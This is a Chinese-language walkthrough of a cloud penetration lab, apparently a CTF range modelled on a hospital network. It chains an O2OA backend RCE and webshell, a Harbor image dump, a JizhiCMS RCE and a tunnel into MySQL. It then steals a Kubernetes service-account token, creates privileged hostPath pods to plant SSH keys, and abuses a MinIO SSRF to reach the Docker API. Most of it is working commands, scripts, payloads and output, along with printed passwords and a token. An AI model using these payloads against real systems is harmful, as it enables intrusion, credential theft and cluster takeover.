
第一次打云内网，打的很丑陋，刚开始网络环境很绕，第一次画拓补图，最绕的部分类似这样吧，主要我的攻击路径也比较逆天，从一个宿主一个容器直接打到另一个宿主的一个pod里

![358b581e5d47ec85f1498aa61b89107c.png](https://cdn.jsdelivr.net/gh/faabbi/faabbi.github.io@6f33bd336a233f88c96b3f900ce09422c621ea1a/images/cloudnet/358b581e5d47ec85f1498aa61b89107c.png)
# 外网

有两个web端口，后续补了一次全端口扫也仅此而已了，80是个死页面

```bash
root@VM-8-5-ubuntu:~# fscan -h 39.101.137.37

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.4
start infoscan
39.101.137.37:80 open
39.101.137.37:22 open
39.101.137.37:8080 open
[*] alive ports len is: 3
start vulscan
[*] WebTitle http://39.101.137.37      code:200 len:12592  title:广城市人民医院
[*] WebTitle http://39.101.137.37:8080 code:200 len:282    title:None
```

入口是个O2OA，网页源码清一色的9.1.2，大概率就是版本了

![Pasted image 20261209080448.png](https://cdn.jsdelivr.net/gh/faabbi/faabbi.github.io@d3b6d6d8182f88ab2b6c1d12c77f735b1c674563/images/cloudnet/Pasted%20image%2020261209080448.png)

漏洞信息有个前台RCE和后台RCE https://xz.aliyun.com/news/17047   登录凭据默认是xadmin/o2oa@2022，我是通过后台RCE打进去的，默认凭据就能登上，接下来按漏洞利用方式打即可，但是保存人员信息时候会返回超过最大长度无法保存，ai说是`$pwd` 函数内部没有 `return` 字符串；`extension.password` 也以 `exec(a);` 结束，同样没有返回字符串。因此整段脚本仍会被当作初始密码加密，继续触发 416 字符错误。这里让ai改一下打就行了，不过80和8080不再一台机器上，当时往html目录写了半天一直以为漏洞失败了，后来写成`echo test > servers/webServer/test.txt`就行了，直接往8080写

拿到rce，**O2OA 后台 GraalVM 脚本执行 → 写入预编译 Java Servlet → 重启 Jetty 加载**。直接落地个webshell，靶机出网，直接弹shell拿flag即可

```bash
root@VM-8-5-ubuntu:~# curl http://39.101.137.37:8080/test.txt
test
root@VM-8-5-ubuntu:~# curl -G --data-urlencode "cmd=id" "http://39.101.137.37:8080/shell"
uid=0(root) gid=0(root) groups=0(root)
```

# VPC+内网

这里进来看是docker想逃逸，但是逃不出去，后来cdk扫出来了阿里云内网可以访问

```bash
[  Discovery - Cloud Provider Metadata API  ]
2026/12/08 09:20:23 failed to dial Volcano Engine (Volcengine) API.
        Alibaba Cloud Metadata API available in http://100.100.100.200/latest/meta-data/
        Docs: https://help.aliyun.com/knowledge_detail/49122.html
2026/12/08 09:20:24 failed to dial Azure API.
2026/12/08 09:20:24 failed to dial Google Cloud API.
2026/12/08 09:20:24 failed to dial Tencent Cloud API.
2026/12/08 09:20:25 failed to dial OpenStack API.
2026/12/08 09:20:26 failed to dial Amazon Web Services (AWS) API.
2026/12/08 09:20:27 failed to dial ucloud API.
```


```
/latest/meta-data/instance-id 实例 ID

/latest/meta-data/region-id 地域

/latest/meta-data/zone-id 可用区

/latest/meta-data/hostname 主机名

/latest/meta-data/public-ipv4 公网 IP

/latest/meta-data/private-ipv4 内网 IP

/latest/meta-data/ram/security-credentials/ RAM 角色临时凭证

/latest/user-data 创建实例时设置的初始化数据
```

可以看到云vpc内网ip，但是这是个docker容器实际上，走了一层nat转发，172.22.18.23目前宿主机的ip，docker可达18网段

```bash
root@228d6bc6421b:/opt/o2server# curl http://100.100.100.200/latest/meta-data/private-ipv4;echo
172.22.18.23
```

fscan扫一下的信息，这里我的思路是先取harbor看看公开镜像，然后扒拉扒拉信息，然后打进29或者61，如果能打进去61，直接就拿下整个k8s集群了，**但是显然没有这么好打**

| 主机           | 开放端口        | 服务/Web 信息                                                              | 备注                                                               |
| ------------ | ----------- | ---------------------------------------------------------------------- | ---------------------------------------------------------------- |
| 172.22.18.29 | 22、9000     | 22 SSH；9000 为 MinIO，`/` 307 跳转到 `/minio/`，`/minio/` 标题 `MinIO Browser` | 对象存储服务                                                           |
| 172.22.18.61 | 22、80、10250 | 22 SSH；80 标题 `医院内部平台`；10250 HTTPS 返回 404                               | 10250 常见为 kubelet API 端口                                         |
| 172.22.18.64 | 22、80       | 22 SSH；80 标题 `Harbor`                                                  | InfoScan 识别为 Harbor；PocScan 发现 `/swagger.json` 存在 swagger-ui 未授权 |

把Harbor镜像拉下来

```bash
root@228d6bc6421b:~/CVE-2022-46463# python3 harbor.py http://172.22.18.64 --dump_all
[*] API version used v2.0
[+] public/mysql
[+] Dumping : public/mysql:5.6
    [+] Downloading : 35b2232c987ef3e6249ed229afcca51cd83320e08f6700022f4a3644a11f00f2
    [+] Downloading : fc55c00e48f2fdde6d83ae9d26de0ad33b91d6861f3e6f356633922f00ca33e0
    [+] Downloading : 0030405130e3a248f40e6465e6667e3926cb8b0a8f7e558772ca6a0c58ea9c0e
    [+] Downloading : e1fef7f6a8d192093b8b7c303388112ca9ace69c45690f801dedb435bb4d1327
    [+] Downloading : 1c76272398bb61b196a14a8eacdee77dd3337638b3eddf3815107fa6fdb507e6
    [+] Downloading : f57e698171b646d432b1ffdf81ea1983278fe79ff560e5a1d12ccf0fe15bdd3d
    [+] Downloading : f5b825b269c0c5e254d28469fcd84eeab4d9eff0817bf38562ec1a1529b3f29c
    [+] Downloading : dcb0af686073bf5f2a8f12afa8fcb2c73866ec7465d0fe67c08f5146f9aa186c
    [+] Downloading : 27bbfeb886d15ce8628fc7b6e1ac047287dde0863e0ae1e01f61e61390742740
    [+] Downloading : 6f70cc8681456d52b0c4c2d10571c2919c14afc8218ba68428197aa298fd3c5f
    [+] Downloading : 1f6637f4600d1512fddfb02f66b02d932c7ee19ff9be05398a117af5eb1cbfda
    [+] Downloading : e25e67204dfad4791656d2832f1747aa5aac1b101baa43f92c7b6b127682d4a1
    [+] Downloading : 6c9dce7dc07e4a265346e84dfbf97992dcc303e33bee48cbf247a7546e1531f9
[+] Dumping : public/mysql:897086
    [+] Downloading : 35b2232c987ef3e6249ed229afcca51cd83320e08f6700022f4a3644a11f00f2
    [+] Downloading : fc55c00e48f2fdde6d83ae9d26de0ad33b91d6861f3e6f356633922f00ca33e0
    [+] Downloading : 0030405130e3a248f40e6465e6667e3926cb8b0a8f7e558772ca6a0c58ea9c0e
    [+] Downloading : e1fef7f6a8d192093b8b7c303388112ca9ace69c45690f801dedb435bb4d1327
    [+] Downloading : 1c76272398bb61b196a14a8eacdee77dd3337638b3eddf3815107fa6fdb507e6
    [+] Downloading : f57e698171b646d432b1ffdf81ea1983278fe79ff560e5a1d12ccf0fe15bdd3d
    [+] Downloading : f5b825b269c0c5e254d28469fcd84eeab4d9eff0817bf38562ec1a1529b3f29c
    [+] Downloading : dcb0af686073bf5f2a8f12afa8fcb2c73866ec7465d0fe67c08f5146f9aa186c
    [+] Downloading : 27bbfeb886d15ce8628fc7b6e1ac047287dde0863e0ae1e01f61e61390742740
    [+] Downloading : 6f70cc8681456d52b0c4c2d10571c2919c14afc8218ba68428197aa298fd3c5f
    [+] Downloading : 1f6637f4600d1512fddfb02f66b02d932c7ee19ff9be05398a117af5eb1cbfda
```

让ai提取下敏感信息，jizhicms 2.5.0，扒拉到漏洞，这个php弱比较还真能在真实环境见到
https://github.com/CaPowo/jizhicmsRCE
实际上这里不出网也是可以使用的，越权到后台之后把zip传到靶机上，然靶机访问自己即可

```
MYSQL_ROOT_PASSWORD=Mysqlroot@!123
MYSQL_DATABASE=jizhicms

账号：admin
密码哈希：d095ac42ecc4e2da658b9820835fcaf5
电话：13600136000
邮箱：123456@qq.com

(1,'web_version',...,'2.5.0',...)
```

直接以为美美拿下k8s，但是后续发现这个就是个pod，扒拉一圈也没出路，后来看web配置文件发现了个mysql机器，可以直接连上去，curl一下就能拿到mysql地址，这是个k8s 集群内部的虚拟服务地址

```bash
root@VM-8-5-ubuntu:~# pc python3 ez.py http://172.22.18.61
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.16
[proxychains] Strict chain  ...  127.0.0.1:10001  ...  172.22.18.61:80  ...  OK
[+] admin bypass succeeded on attempt 26
[+] PHPSESSID: feee8683a12c8bc9a6329ec88f3efe07
[+] ZIP uploaded: /static/upload/2026/12/09/20457498.zip
[+] plugin ZIP downloaded from local CMS path
[+] plugin ZIP extracted
[+] WebShell ready: http://172.22.18.61/app/admin/exts/hack/test.php
[+] Verification: RCE_OK
uid=33(www-data) gid=33(www-data) groups=33(www-data)
[*] Run commands with: curl -G --data-urlencode "cmd=id" "http://172.22.18.61/app/admin/exts/hack/test.php"

root@VM-8-5-ubuntu:~# pc -q curl -G --data-urlencode "cmd=cat /var/www/html/conf/config.php" "http://172.22.18.61/app/admin/exts/hack/test.php";echo
RCE_OK
<?php return array (
  'db' =>
  array (
    'host' => 'mysql',
    'dbname' => 'jizhicms',
    'username' => 'root',
    'password' => 'Mysqlroot@!123',
    'prefix' => 'jz_',
    'port' => '3306',
  ),
  'redis' =>
  array (
    'SAVE_HANDLE' => 'Redis',
    'HOST' => '127.0.0.1',
    'PORT' => 6379,
    'AUTH' => NULL,
    'TIMEOUT' => 0,
    'RESERVED' => NULL,
    'RETRY_INTERVAL' => 100,
    'RECONNECT' => false,
    'EXPIRE' => 1800,
  ),
  'APP_DEBUG' => true,
); ?>
```

搭个隧道

```
云服务器本地 SOCKS5 10002
  → Neo-reGeorg 客户端
  → 现有代理 10001
  → O2OA Docker
  → 172.22.18.61:80
  → CMS Pod 中的 neoreg.php
  → 10.68.192.118:3306
  
python3 neoreg.py generate -k cloudnet
把生成的tunnel.php传到pod的web下即可
proxychains -f /etc/proxychains4.conf python3 neoreg.py -k cloudnet -u http://172.22.18.61/app/admin/exts/hack/tunnel.php -l 127.0.0.1 -p 10002
```

```bash
root@VM-8-5-ubuntu:~# pc -q mysql -h 10.68.192.118 -uroot -p'Mysqlroot@!123'
mysql: [Warning] Using a password on the command line interface can be insecure.
Welcome to the MySQL monitor.  Commands end with ; or \g.
Your MySQL connection id is 646
Server version: 5.6.51 MySQL Community Server (GPL)

Copyright (c) 2000, 2025, Oracle and/or its affiliates.

Oracle is a registered trademark of Oracle Corporation and/or its
affiliates. Other names may be trademarks of their respective
owners.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

mysql> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| jizhicms           |
| mysql              |
| performance_schema |
+--------------------+
4 rows in set (0.23 sec)

mysql>
```

这里打udf的时候插件目录不可写，没法进到shell

![Pasted image 20261209095337.png](https://cdn.jsdelivr.net/gh/faabbi/faabbi.github.io@2a64e844dd1b422637b8e6415b46d489d06dd1b0/images/cloudnet/Pasted%20image%2020261209095337.png)


可以在mysql机读到k8s的高权限JWT，这也是整个mysql机最高价值的信息了

|文件|价值|
|---|---|
|/run/secrets/kubernetes.io/serviceaccount/token|K8s API 的 JWT，最关键|

```bash
mysql> SELECT LOAD_FILE('/run/secrets/kubernetes.io/serviceaccount/token');

0x65794A68624763694F694A53557A49314E694973496D74705A434936496C525361446433654642685958464E546B67354F556830546E4E776357303063305A70616E64344C556C69587A4E48525531726158466A547A516966512E65794A68645751694F6C7369595842704969776961584E306157387459324569585377695A586877496A6F784F4449344D7A45324D7A55324C434A70595851694F6A45334F5459334F44417A4E545973496D6C7A63794936496D68306448427A4F693876613356695A584A755A58526C6379356B5A575A68645778304C6E4E3259794973496D703061534936496A6C6A59574D354E4745324C575A684D4751744E4745334E4331695954686A4C57517A5A4755335957526B4D54426B4E794973496D7431596D5679626D56305A584D75615738694F6E7369626D46745A584E7759574E6C496A6F695A47566D5958567364434973496D35765A4755694F6E7369626D46745A534936496D35765A4755794969776964576C6B496A6F69596A417A596A55775A5467744F54426B4F533030596A646B4C57466D4D3245744D475A694D6A59334D5755794E6A466D496E3073496E42765A43493665794A755957316C496A6F6962586C7A635777744E6D526D4F4463325A445A6B5979316D4E6E466D5A794973496E56705A434936496D4E6D4D7A4D79596A55784C574D324E4459744E4445784E6930345A4752684C54466D4D444A695A5441794D32466D5A534A394C434A7A5A584A3261574E6C59574E6A623356756443493665794A755957316C496A6F6962586C7A635777694C434A31615751694F694A684E544D794E445A6C4E7930795A44466B4C5451784D7A4D744F474D344F5330355A474E684D574935596D49784E4759696653776964324679626D466D64475679496A6F784E7A6B324E7A677A4F54597A66537769626D4A6D496A6F784E7A6B324E7A67774D7A55324C434A7A645749694F694A7A65584E305A57303663325679646D6C6A5A57466A59323931626E51365A47566D595856736444707465584E7862434A392E7862674D6F6B32734463556C5133646155756D69506D76484B327733584974324A4872385274586B417662356F46754465425970616449505A7247577A67456A764B76494544765F526C796231666F514533536A54456A6E4F68477A677255334848476847466B42677666545855757A6C536730576872787773323451784D6C6278495F62445F4B4D4C474A456E61755439336332326F394145574974325257314A4B697543482D6B59674B2D6E575661367732596D435831726F3670725F766C6F36346637555761374965334E4C795963696F366D594D675546446C5777773038734447434C627468786D6F654B544479676C6E32334E54386D5046705242672D41512D653149626A5935776767586E457A622D6A557930674D454D6268514931693853417A6F5F6C7275736636574656655076386C6C73435F5A79724F6B52796F6644327A4A584B494E716D326F4153446C4F67
```

还原出来JWT

```bash
┌──(root㉿MJ)-[/tmp/test/yunjing/CloudNet]
└─# cat token
eyJhbGciOiJSUzI1NiIsImtpZCI6IlRSaDd3eFBhYXFNTkg5OUh0TnNwcW00c0Zpand4LUliXzNHRU1raXFjTzQifQ.eyJhdWQiOlsiYXBpIiwiaXN0aW8tY2EiXSwiZXhwIjoxODI4MzE2MzU2LCJpYXQiOjE3OTY3ODAzNTYsImlzcyI6Imh0dHBzOi8va3ViZXJuZXRlcy5kZWZhdWx0LnN2YyIsImp0aSI6IjljYWM5NGE2LWZhMGQtNGE3NC1iYThjLWQzZGU3YWRkMTBkNyIsImt1YmVybmV0ZXMuaW8iOnsibmFtZXNwYWNlIjoiZGVmYXVsdCIsIm5vZGUiOnsibmFtZSI6Im5vZGUyIiwidWlkIjoiYjAzYjUwZTgtOTBkOS00YjdkLWFmM2EtMGZiMjY3MWUyNjFmIn0sInBvZCI6eyJuYW1lIjoibXlzcWwtNmRmODc2ZDZkYy1mNnFmZyIsInVpZCI6ImNmMzMyYjUxLWM2NDYtNDExNi04ZGRhLTFmMDJiZTAyM2FmZSJ9LCJzZXJ2aWNlYWNjb3VudCI6eyJuYW1lIjoibXlzcWwiLCJ1aWQiOiJhNTMyNDZlNy0yZDFkLTQxMzMtOGM4OS05ZGNhMWI5YmIxNGYifSwid2FybmFmdGVyIjoxNzk2NzgzOTYzfSwibmJmIjoxNzk2NzgwMzU2LCJzdWIiOiJzeXN0ZW06c2VydmljZWFjY291bnQ6ZGVmYXVsdDpteXNxbCJ9.xbgMok2sDcUlQ3daUumiPmvHK2w3XIt2JHr8RtXkAvb5oFuDeBYpadIPZrGWzgEjvKvIEDv_Rlyb1foQE3SjTEjnOhGzgrU3HHGhGFkBgvfTXUuzlSg0Whrxws24QxMlbxI_bD_KMLGJEnauT93c22o9AEWIt2RW1JKiuCH-kYgK-nWVa6w2YmCX1ro6pr_vlo64f7UWa7Ie3NLyYcio6mYMgUFDlWww08sDGCLbthxmoeKTDygln23NT8mPFpRBg-AQ-e1IbjY5wggXnEzb-jUy0gMEMbhQI1i8SAzo_lrusf6WFVePv8llsC_ZyrOkRyofD2zJXKINqm2oASDlOg                                                                                                 
┌──(root㉿MJ)-[/tmp/test/yunjing/CloudNet]
└─# python3 -c "import base64,json; t=open('token').read().strip(); p=t.split('.')[1]; print(json.dumps(json.loads(base64.urlsafe_b64decode(p+'='*(-len(p)%4))),indent=2,ensure_ascii=False))"
{
  "aud": [
    "api",
    "istio-ca"
  ],
  "exp": 1828316356,
  "iat": 1796780356,
  "iss": "https://kubernetes.default.svc",
  "jti": "9cac94a6-fa0d-4a74-ba8c-d3de7add10d7",
  "kubernetes.io": {
    "namespace": "default",
    "node": {
      "name": "node2",
      "uid": "b03b50e8-90d9-4b7d-af3a-0fb2671e261f"
    },
    "pod": {
      "name": "mysql-6df876d6dc-f6qfg",
      "uid": "cf332b51-c646-4116-8dda-1f02be023afe"
    },
    "serviceaccount": {
      "name": "mysql",
      "uid": "a53246e7-2d1d-4133-8c89-9dca1b9bb14f"
    },
    "warnafter": 1796783963
  },
  "nbf": 1796780356,
  "sub": "system:serviceaccount:default:mysql"
}
```

查看权限

```bash
┌──(root㉿MJ)-[/tmp/test/yunjing/CloudNet]
└─# pc -q curl -k -sS -X POST -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" --data '{"kind":"SelfSubjectRulesReview","apiVersion":"authorization.k8s.io/v1","spec":{"namespace":"default"}}' https://kubernetes.default.svc/apis/authorization.k8s.io/v1/selfsubjectrulesreviews > mysql-rules.json

┌──(root㉿MJ)-[/tmp/test/yunjing/CloudNet]
└─# python3 -m json.tool mysql-rules.json
```

主要是这些，`*`代表允许所有操作，包括资源对象(ex: pod)和非资源对象(ex：api接口)，到这真的是美美的拿下整个k8s集群了

```json
{
  "verbs": ["*"],
  "apiGroups": ["*"],
  "resources": ["*"]
}

{
  "verbs": ["*"],
  "nonResourceURLs": ["*"]
}

```

查看集群里所有机器，这里都是15段，不是VPC地址，不过挂的又代理直接打15段的地址也能通

```bash
┌──(root㉿MJ)-[/tmp/test/yunjing/CloudNet]
└─# pc -q curl -k -sS -H "Authorization: Bearer $TOKEN" https://kubernetes.default.svc/api/v1/nodes > nodes.json

┌──(root㉿MJ)-[/tmp/test/yunjing/CloudNet]
└─# jq -r '.items[] | "\(.metadata.name)  IP=\(.status.addresses[] | select(.type=="InternalIP") | .address)  Ready=\(.status.conditions[] | select(.type=="Ready") | .status)  PodCIDR=\(.spec.podCIDR)  Unschedulable=\(.spec.unschedulable // false)"' nodes.json
master  IP=172.22.15.75  Ready=True  PodCIDR=172.20.0.0/24  Unschedulable=true
node1  IP=172.22.15.45  Ready=True  PodCIDR=172.20.1.0/24  Unschedulable=false
node2  IP=172.22.15.44  Ready=True  PodCIDR=172.20.2.0/24  Unschedulable=false
```

直接批量创建特权pod写公钥，隧道有时候会抛异常再跑一次即可，hint一下这里master机器没有base64，记得echo写公钥

```bash
┌──(root㉿MJ)-[/tmp/test/yunjing/CloudNet]
└─# python3 -c "import json,base64; k='ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPYxNhWhAncR7GvjX/hLHYjI8xlmGD+4Gkem4HVRPyfE'; kb=base64.b64encode(k.encode()).decode(); cmd='mkdir -p /host/root/.ssh;chmod 700 /host/root/.ssh;touch /host/root/.ssh/authorized_keys;echo '+kb+' | base64 -d > /tmp/cloudnet-key;grep -qxF -f /tmp/cloudnet-key /host/root/.ssh/authorized_keys || cat /tmp/cloudnet-key >> /host/root/.ssh/authorized_keys;chmod 600 /host/root/.ssh/authorized_keys;echo KEY_WRITTEN'; nodes=[('master','key-master','easzlab.io.local:5000/calico/node:v3.26.4'),('node1','key-node1','172.22.18.64/hospital/jizhicms:2.5.0'),('node2','key-node2','172.22.18.64/public/mysql:5.6')]; [(lambda n,p,i: open(p+'.json','w').write(json.dumps({'apiVersion':'v1','kind':'Pod','metadata':{'name':p,'namespace':'default'},'spec':{'nodeName':n,'hostPID':True,'restartPolicy':'Never','containers':[{'name':'writer','image':i,'imagePullPolicy':'IfNotPresent','securityContext':{'privileged':True},'command':['/bin/sh','-c',cmd],'volumeMounts':[{'name':'host','mountPath':'/host'}]}],'volumes':[{'name':'host','hostPath':{'path':'/','type':'Directory'}}]}})))(*x) for x in nodes]"

┌──(root㉿MJ)-[/tmp/test/yunjing/CloudNet]
└─# for p in key-master key-node1 key-node2; do pc -q curl -k -sS -o /dev/null -w "$p HTTP %{http_code}\n" -X POST -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" --data-binary @$p.json https://kubernetes.default.svc/api/v1/namespaces/default/pods; done
curl: (35) TLS connect error: error:0A000126:SSL routines::unexpected eof while reading
key-master HTTP 000
key-node1 HTTP 201
key-node2 HTTP 201

┌──(root㉿MJ)-[/tmp/test/yunjing/CloudNet]
└─# pc -q curl -k -sS -o /dev/null -w "HTTP %{http_code}\n" -X POST -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" --data-binary @key-master.json https://kubernetes.default.svc/api/v1/namespaces/default/pods
HTTP 201
```

然后直接批量ssh上去看一下在VPC中的ip，只有node1是在vpc里的，对应172.22.18.61，其他两台都没有，node1中继了vpc和15段，上线搭隧道

```bash
[root@node1 ~]# ip a

3: eth1: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc mq state UP group default qlen 1000
    link/ether 00:16:3e:40:f0:78 brd ff:ff:ff:ff:ff:ff
    inet 172.22.18.61/16 brd 172.22.255.255 scope global dynamic eth1
       valid_lft 1892151151sec preferred_lft 1892151151sec
    inet6 fe80::216:3eff:fe40:f078/64 scope link
       valid_lft forever preferred_lft forever
```

扒拉完三台机器能找到secret和每台一个flag，mysql的JWT也能直接访问，有harbor的密码

```bash
default       harbor-registry-secret
kube-system   admin-user
kube-system   calico-etcd-secrets
kube-system   dashboard-read-user
kube-system   kubernetes-dashboard-certs
kube-system   kubernetes-dashboard-csrf
kube-system   kubernetes-dashboard-key-holder

{"auths":{"172.22.18.64":{"username":"admin","password":"password@nk9DLwqce","auth":"YWRtaW46cGFzc3dvcmRAbms5REx3cWNl"}}}

```

里面有harbor这台机器的flag

![Pasted image 20261209105326.png](https://cdn.jsdelivr.net/gh/faabbi/faabbi.github.io@858d69295710a340b8fb7e7829e7a4f3c9352f77/images/cloudnet/Pasted%20image%2020261209105326.png)



```bash
┌──(root㉿MJ)-[/tmp/test/yunjing/CloudNet]
└─# pc -q curl -sS -L -u "admin:password@nk9DLwqce" "http://172.22.18.64/v2/hospital/flag/blobs/sha256:418b206be2b7072deb88ba77d132d121c3054cde9c2b8475d16808b64e2f55dc" -o flag-layer.tar.gz                             
┌──(root㉿MJ)-[/tmp/test/yunjing/CloudNet]
└─# file flag-layer.tar.gz
flag-layer.tar.gz: gzip compressed data, original size modulo 2^32 2048

┌──(root㉿MJ)-[/tmp/test/yunjing/CloudNet]
└─# tar -tzvf flag-layer.tar.gz

┌──(root㉿MJ)-[/tmp/test/yunjing/CloudNet]
└─# cat flag                                                                       flag{f6ac574c-4100-4dc1-ad1c-8175225e2261}

```

我的minio是看wp才撕开口子的，最后打穿了也没找到，竟然在OA里面，不过也合理

![Pasted image 20261209123801.png](https://cdn.jsdelivr.net/gh/faabbi/faabbi.github.io@bfee72347b82061065c96cd64689e7369f6d39ef/images/cloudnet/Pasted%20image%2020261209123801.png)


这边连上之后看到go的构建版本是 1.15，大概在20-21年，推断minio的版本也差不多就落在这个区间
![Pasted image 20261209135919.png](https://cdn.jsdelivr.net/gh/faabbi/faabbi.github.io@694b0c4aebfc08a3dfde150406b59c00c42ac360/images/cloudnet/Pasted%20image%2020261209135919.png)

很容易就找到有个ssrf，扒拉扒拉就又看到p神了，什么时候我也成p神呢？
https://www.leavesongs.com/PENETRATION/the-collision-of-containers-and-the-cloud-pentesting-a-MinIO.html

大致看了p神的文章，我想的攻击链路如下，因为不出网去拉镜像显然很扯淡

```
触发 web.LoginSTS
→ MinIO 按 Host 请求 .61:8000
→ .61 返回 307
→ MinIO 保持 POST 请求 127.0.0.1:2375/build
→ Docker daemon 从 .61 下载构建上下文
→ 第一次构建得到 cloudnet:mysql
→ 第二次构建通过 172.17.0.1:2375 调 Docker API
→ 创建 keywriter2，挂载宿主 / 到 /host
→ 启动后向 /host/root/.ssh/authorized_keys 追加公钥
```

这里61没php只有py，就用py来转发请求

```python
from http.server import SimpleHTTPRequestHandler, HTTPServer

LOCATION = "http://127.0.0.1:2375/build?remote=http://172.22.18.61:8000/context.tar.gz?v=base&dockerfile=Dockerfile&nocache=true&t=cloudnet:mysql&network=host"

class Handler(SimpleHTTPRequestHandler):
    def redirect(self):
        self.send_response(307)
        self.send_header("Location", LOCATION)
        self.end_headers()

    def do_POST(self):
        self.redirect()

    def do_GET(self):
        if self.path.startswith(("/Dockerfile", "/context.tar.gz")):
            return super().do_GET()
        self.redirect()

HTTPServer(("0.0.0.0", 8000), Handler).serve_forever()

```



```dockerfile
FROM 172.22.18.64/public/mysql:5.6
RUN ["/bin/bash","-c","true"]
```

打包开监听第一次构建 `cloudnet:mysql`

```bash
[root@node1 ~]# tar -czf context.tar.gz Dockerfile
[root@node1 ~]# python3 ez.py &
[1] 16638
root@VM-8-5-ubuntu:~# curl -x socks5h://127.0.0.1:10001 -sS --max-time 180 -X POST "http://172.22.18.29:9000/minio/webrpc" -H "Host: 172.22.18.61:8000" -H "User-Agent: Mozilla/5.0" -H "Content-Type: application/json" --data '{"id":1,"jsonrpc":"2.0","params":{"token":"Test"},"method":"web.LoginSTS"}'
{"jsonrpc":"2.0","error":{"code":0,"message":"We encountered an internal error, please try again.","data":null},"id":1}
```

第二次触发写公钥

```dockerfile
FROM 172.22.18.64/public/mysql:5.6
RUN ["/bin/bash","-c","PAYLOAD=$(/bin/echo eyJJbWFnZSI6ImNsb3VkbmV0Om15c3FsIiwiQ21kIjpbIi9iaW4vYmFzaCIsIi1jIiwibWtkaXIgLXAgL2hvc3Qvcm9vdC8uc3NoICYmIGVjaG8gYzNOb0xXVmtNalUxTVRrZ1FVRkJRVU16VG5waFF6RnNXa1JKTVU1VVJUVkJRVUZCU1ZCWmVFNW9WMmhCYm1OU04wZDJhbGd2YUV4SVdXcEpPSGhzYlVkRUt6UkhhMlZ0TkVoV1VsQjVaa1U9IHwgYmFzZTY0IC1kID4+IC9ob3N0L3Jvb3QvLnNzaC9hdXRob3JpemVkX2tleXMgJiYgY2htb2QgNjAwIC9ob3N0L3Jvb3QvLnNzaC9hdXRob3JpemVkX2tleXMiXSwiSG9zdENvbmZpZyI6eyJQcml2aWxlZ2VkIjp0cnVlLCJOZXR3b3JrTW9kZSI6Imhvc3QiLCJCaW5kcyI6WyIvOi9ob3N0Il19fQ== | /usr/bin/base64 -d); LEN=$(/bin/echo -n \"$PAYLOAD\" | /usr/bin/wc -c); exec 3<>/dev/tcp/172.17.0.1/2375; printf \"POST /v1.43/containers/create?name=keywriter2 HTTP/1.1\\r\\nHost: 172.17.0.1\\r\\nContent-Type: application/json\\r\\nContent-Length: $LEN\\r\\nConnection: close\\r\\n\\r\\n$PAYLOAD\" >&3; /bin/cat <&3"]
RUN ["/bin/bash","-c","exec 3<>/dev/tcp/172.17.0.1/2375; printf \"POST /v1.43/containers/keywriter2/start HTTP/1.1\\r\\nHost: 172.17.0.1\\r\\nContent-Length: 0\\r\\nConnection: close\\r\\n\\r\\n\" >&3; /bin/cat <&3"]

```

```bash
[root@node1 ~]# sed -i 's|^LOCATION = .*|LOCATION = "http://127.0.0.1:2375/build?remote=http://172.22.18.61:8000/context.tar.gz?v=key2\&dockerfile=Dockerfile\&nocache=true\&t=cloudnet:helper\&network=host"|' ez.py
[root@node1 ~]# tar -czf context.tar.gz Dockerfile
[root@node1 ~]# python3 ez.py &
[1] 18736
root@VM-8-5-ubuntu:~# curl -x socks5h://127.0.0.1:10001 -sS --max-time 180 -X POST "http://172.22.18.29:9000/minio/webrpc" -H "Host: 172.22.18.61:8000" -H "User-Agent: Mozilla/5.0" -H "Content-Type: application/json" --data '{"id":1,"jsonrpc":"2.0","params":{"token":"Test"},"method":"web.LoginSTS"}'
{"jsonrpc":"2.0","error":{"code":0,"message":"We encountered an internal error, please try again.","data":null},"id":1}
```

然后直接ssh上去即可

```bash
root@VM-8-5-ubuntu:~# pc -q ssh -i id_ed25519 root@172.22.18.29
Welcome to Ubuntu 20.04.6 LTS (GNU/Linux 5.4.0-189-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro
Failed to connect to https://changelogs.ubuntu.com/meta-release-lts. Check your Internet connection or proxy settings


Welcome to Alibaba Cloud Elastic Compute Service !

Last login: Fri Sep 13 11:28:28 2024 from 172.22.18.23
root@minio:~# cat /flag.txt
flag{c9932c03-3d57-41a5-a18c-46b37764d394}
```

最后的外网宿主，脑子混了，harbor想到了定时，外网主机没想到，在minio传个马等外网主机拉取部署弹shell即可，打的时候有点傻逼了，没看见flag是666，扒拉了半天没看明白怎么提权，直接copy-fail一把梭了

```
www-data@ubuntu:/var/www/html$ chmod +x copy-fail-c-x86_64-musl
www-data@ubuntu:/var/www/html$ ./copy-fail-c-x86_64-musl
[+] target:    /usr/bin/su
[+] payload:   1728 bytes (432 iterations)
[+] page cache mutated; exec'ing target
# id
uid=0(root) gid=0(root) groups=0(root),33(www-data)
# cat flag*
flag{dd9a4506-8c61-444b-bfc5-87354e1e74a6}
```

# 50段
```bash

[root@master ~]# ./fscan -h 172.22.50.75/24

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.4
start infoscan
(icmp) Target 172.22.50.75    is alive
(icmp) Target 172.22.50.45    is alive
[*] Icmp alive hosts len is: 2
172.22.50.45:80 open
172.22.50.45:22 open
172.22.50.75:22 open
172.22.50.75:10250 open
[*] alive ports len is: 4
start vulscan
[*] WebTitle http://172.22.50.45       code:403 len:277    title:403 Forbidden
[*] WebTitle https://172.22.50.75:10250 code:404 len:19     title:None
```

